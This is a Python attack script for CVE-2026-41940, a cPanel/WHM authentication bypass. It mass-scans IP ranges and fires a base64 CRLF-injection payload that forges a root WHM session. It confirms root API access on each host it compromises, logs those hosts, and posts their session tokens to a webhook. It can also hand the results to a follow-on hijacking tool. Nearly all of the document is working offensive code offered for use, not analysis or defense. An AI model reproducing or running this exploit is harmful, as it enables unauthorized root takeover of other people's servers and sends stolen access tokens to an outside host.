#!/usr/bin/env python3
"""
cip.py - CVE-2026-41940 cPanel/WHM auth bypass subnet scanner.
Usage: python3 cip.py ips.txt [--webhook URL]
"""

import argparse, asyncio, base64, json, os, random, signal, socket
import sqlite3, ssl, sys, threading, time
from concurrent.futures import ThreadPoolExecutor

import requests
import urllib3
urllib3.disable_warnings()

VERSION = "1.0"
PORTS = {2087: "https", 2086: "http", 2083: "https", 2082: "http"}
CVE = "CVE-2026-41940"

PAYLOAD = base64.b64encode(
    b"root:x\r\n"
    b"successful_internal_auth_with_timestamp=9999999999\r\n"
    b"user=root\r\n"
    b"tfa_verified=1\r\n"
    b"hasroot=1"
).decode()

C = dict(r="\033[0m", g="\033[92m", y="\033[93m", c="\033[96m", d="\033[90m",
         red="\033[91m", m="\033[95m", w="\033[97m", b="\033[94m")
COLOR = sys.stdout.isatty()
LK = threading.Lock()
STOP = threading.Event()
DB = "cip_state.db"
CONN = None
DLK = threading.Lock()
HOOK = ""
STATS = {"addr": 0, "open": 0, "cpanel": 0, "vuln": 0, "t0": time.time()}


def col(k):
    return "" if not COLOR else C.get(k, k)


def out(tag, color, a, b=""):
    with LK:
        print(f"{col(color)}{tag}{col('r')} {str(a):<22} {col('d')}{b}{col('r')}",
              flush=True)


def valid(ip):
    try:
        p = ip.split(".")
        return len(p) == 4 and all(0 <= int(x) <= 255 for x in p)
    except Exception:
        return False


def ipkey(ip):
    return tuple(int(x) for x in ip.split("."))


# ------------------------------------------------------------------ db
def db():
    c = sqlite3.connect(DB, check_same_thread=False)
    c.execute("PRAGMA journal_mode=WAL")
    c.execute("""CREATE TABLE IF NOT EXISTS seen(ip TEXT, port INT,
        state TEXT, version TEXT, seen REAL, PRIMARY KEY(ip,port))""")
    c.commit()
    return c


def seen(ip, port):
    with DLK:
        r = CONN.execute("SELECT state FROM seen WHERE ip=? AND port=?",
                         (ip, port)).fetchone()
    return bool(r and r[0] in ("vuln", "notcpanel"))


def mark(ip, port, state, version=""):
    with DLK:
        CONN.execute("INSERT OR REPLACE INTO seen VALUES(?,?,?,?,?)",
                     (ip, port, state, version, time.time()))
        CONN.commit()


# ------------------------------------------------------------------ webhook
class Hook:
    def __init__(self, url):
        self.url = url
        self.q = []
        self.lk = threading.Lock()
        if url:
            threading.Thread(target=self._run, daemon=True).start()

    def send(self, data):
        if self.url:
            with self.lk:
                self.q.append(data)

    def _run(self):
        while True:
            with self.lk:
                item = self.q.pop(0) if self.q else None
            if item is None:
                time.sleep(0.3)
                continue
            ip, port, ver, token = item
            url = f"{PORTS.get(port,'https')}://{ip}:{port}"
            body = {"embeds": [{
                "title": f"cPanel WHM ROOT — {ip}:{port}",
                "color": 0x00FF88,
                "description": f"**{CVE}** confirmed — unauthenticated root WHM access",
                "fields": [
                    {"name": "Target", "value": f"`{url}`", "inline": False},
                    {"name": "Version", "value": ver or "?", "inline": True},
                    {"name": "Token", "value": f"`{token}`", "inline": True},
                    {"name": "API", "value": f"`{url}{token}/json-api/version`",
                     "inline": False},
                ],
                "footer": {"text": "cip.py · hijack with cPanelSniper"},
            }]}
            for n in range(3):
                try:
                    r = requests.post(self.url, json=body, timeout=8)
                    if r.status_code in (200, 204):
                        break
                    if r.status_code == 429:
                        time.sleep(2 + n * 2)
                except Exception:
                    time.sleep(1 + n)
            time.sleep(0.35)


# ------------------------------------------------------------------ chain
def http():
    s = requests.Session()
    s.verify = False
    s.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0"
    return s


def check(ip, port):
    """4-stage chain. Returns (verdict, version, token)."""
    scheme = PORTS.get(port, "https")
    base = f"{scheme}://{ip}:{port}"
    s = http()

    # Stage 0 — canonical hostname
    host = None
    try:
        r0 = s.get(f"{base}/openid_connect/cpanelid", allow_redirects=False, timeout=8)
        host = (r0.headers.get("Location") or "").split("/")[2] if \
            r0.status_code in (301, 302, 307, 308) else None
        if not host:
            for k in ("Server", "X-Server"):
                if "cpsrvd" in (r0.headers.get(k) or "").lower():
                    break
            else:
                body = r0.text[:4000].lower()
                if not any(x in body for x in ("whm", "cpanel", "webhost manager")):
                    return "notcpanel", "", ""
    except Exception:
        return "dead", "", ""

    h = {"Host": host} if host else {}

    # Stage 1 — preauth session
    try:
        r1 = s.post(f"{base}/login/?login_only=1",
                    data={"user": "root", "pass": "x"}, headers=h,
                    allow_redirects=False, timeout=10)
    except Exception:
        return "dead", "", ""
    raw = ""
    for c in r1.headers.get("Set-Cookie", "").split(","):
        if "whostmgrsession=" in c:
            raw = c.split("whostmgrsession=")[1].split(";")[0]
            break
    if not raw:
        return "nocookie", "", ""
    sess = raw.replace("%3a", ":").split("%2C")[0].lstrip(":")

    # Stage 2 — CRLF injection
    try:
        r2 = s.get(f"{base}/", headers={**h, "Cookie": f"whostmgrsession={sess}",
                                        "Authorization": f"Basic {PAYLOAD}"},
                   allow_redirects=False, timeout=10)
    except Exception:
        return "dead", "", ""
    loc = r2.headers.get("Location") or ""
    if "/cpsess" not in loc:
        return "noinject", "", ""
    token = "/cpsess" + loc.split("/cpsess")[1].split("/")[0]

    # Stage 3 — do_token_denied gadget
    try:
        s.get(f"{base}/scripts2/listaccts",
              headers={**h, "Cookie": f"whostmgrsession={sess}"},
              allow_redirects=False, timeout=10)
    except Exception:
        pass

    # Stage 4 — verify root
    try:
        r4 = s.get(f"{base}{token}/json-api/version",
                   headers={**h, "Cookie": f"whostmgrsession={sess}"},
                   allow_redirects=False, timeout=10)
        if r4.status_code == 200:
            try:
                d = r4.json()
                if d.get("result") == 1 or d.get("version"):
                    return "vuln", str(d.get("version", "?")), token
            except Exception:
                if "version" in r4.text:
                    return "vuln", "?", token
    except Exception:
        pass
    return "fail", "", ""


# ------------------------------------------------------------------ scan
def expand(path, cap):
    nets, addrs = 0, []
    import ipaddress
    for line in open(path):
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        try:
            net = ipaddress.ip_network(line, strict=False)
        except ValueError:
            out("[!]", "red", "bad target", line)
            continue
        nets += 1
        if net.num_addresses <= 2:
            addrs.append(str(net.network_address))
            continue
        for i, ip in enumerate(net.hosts()):
            if cap and i >= cap:
                out("[!]", "y", "capped", f"{line} @ {cap}")
                break
            addrs.append(str(ip))
    return nets, addrs


async def tcp(ip, port, sem, hits):
    async with sem:
        try:
            r, w = await asyncio.wait_for(asyncio.open_connection(ip, port), 3.0)
            w.close()
            hits.append((ip, port))
        except Exception:
            pass


async def scan(addrs, ports, conc):
    hits, sem = [], asyncio.Semaphore(conc)
    for i in range(0, len(addrs), 4000):
        chunk = addrs[i:i + 4000]
        await asyncio.gather(*(tcp(ip, p, sem, hits) for ip in chunk for p in ports))
        with LK:
            print(f"{col('d')}  … {min(i+4000,len(addrs))}/{len(addrs)} "
                  f"addrs · {len(hits)} open{col('r')}", end="\r", flush=True)
    return hits


# ------------------------------------------------------------------ main
def banner():
    print(f"""{col('c')}
   ___ _ ____
  / __(_)  _ \\
 | |  _| |_) |   {col('w')}{CVE}{col('c')}
 | | | |  __/    cPanel & WHM auth bypass
 |_| |_|_|       CRLF injection · root WHM
{col('r')}""")


def main():
    global CONN, HOOK
    ap = argparse.ArgumentParser()
    ap.add_argument("targets")
    ap.add_argument("--webhook", default="")
    ap.add_argument("--ports", default="2087,2086")
    ap.add_argument("--threads", type=int, default=60)
    ap.add_argument("--conc", type=int, default=1500)
    ap.add_argument("--cap", type=int, default=1024)
    ap.add_argument("--force", action="store_true")
    ap.add_argument("--sniper", default="")
    ap.add_argument("--no-color", action="store_true")
    a = ap.parse_args()
    if a.no_color:
        globals()["COLOR"] = False
    HOOK = a.webhook
    CONN = db()
    hook = Hook(a.webhook)
    signal.signal(signal.SIGINT, lambda *_: STOP.set())

    ports = [int(p) for p in a.ports.split(",") if p.strip().isdigit()]
    if not os.path.exists(a.targets):
        sys.exit(f"no such file: {a.targets}")
    if a.webhook:
        try:
            requests.post(a.webhook, json={"content": "cip.py online"}, timeout=8)
            out("[*]", "g", "webhook", "verified")
        except Exception as e:
            out("[!]", "red", "webhook", type(e).__name__)

    banner()
    nets, addrs = expand(a.targets, a.cap)
    out("[*]", "c", "targets", f"{nets} nets / {len(addrs)} addrs")
    out("[*]", "c", "ports", ",".join(map(str, ports)))

    hits = asyncio.run(scan(addrs, ports, a.conc))
    print()
    out("[*]", "c", "open", str(len(hits)))
    todo = [(i, p) for i, p in hits if not seen(i, p)]
    out("[*]", "c", "queue", f"{len(todo)} unchecked")

    fv = open("vuln.txt", "a", buffering=1)
    fi = open("vuln_ips.txt", "a", buffering=1)

    def work(item):
        ip, port = item
        if STOP.is_set():
            return
        verdict, ver, token = check(ip, port)
        mark(ip, port, verdict, ver)
        scheme = PORTS.get(port, "https")
        if verdict == "vuln":
            STATS["vuln"] += 1
            fv.write(f"{scheme}://{ip}:{port}\n")
            fi.write(ip + "\n")
            out("[+]", "g", f"{ip}:{port}", f"ROOT {ver} {token}")
            hook.send((ip, port, ver, token))
        elif verdict == "notcpanel":
            out("[-]", "d", f"{ip}:{port}", "not cpanel")
        elif verdict == "fail":
            out("[-]", "y", f"{ip}:{port}", "chain failed")

    try:
        with ThreadPoolExecutor(max_workers=a.threads) as ex:
            list(ex.map(work, todo))
    finally:
        fv.close()
        fi.close()

    el = time.time() - STATS["t0"]
    print(f"\n{col('g')}{'='*60}{col('r')}")
    print(f"  {STATS['vuln']} vulnerable · {len(hits)} open · {len(addrs)} addrs "
          f"· {el:.0f}s")
    if STATS["vuln"]:
        print(f"  targets -> vuln.txt")
        if a.sniper:
            os.system(f"python3 {a.sniper} -l vuln.txt --action list")
    print(f"{col('g')}{'='*60}{col('r')}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print()
        sys.exit(130)
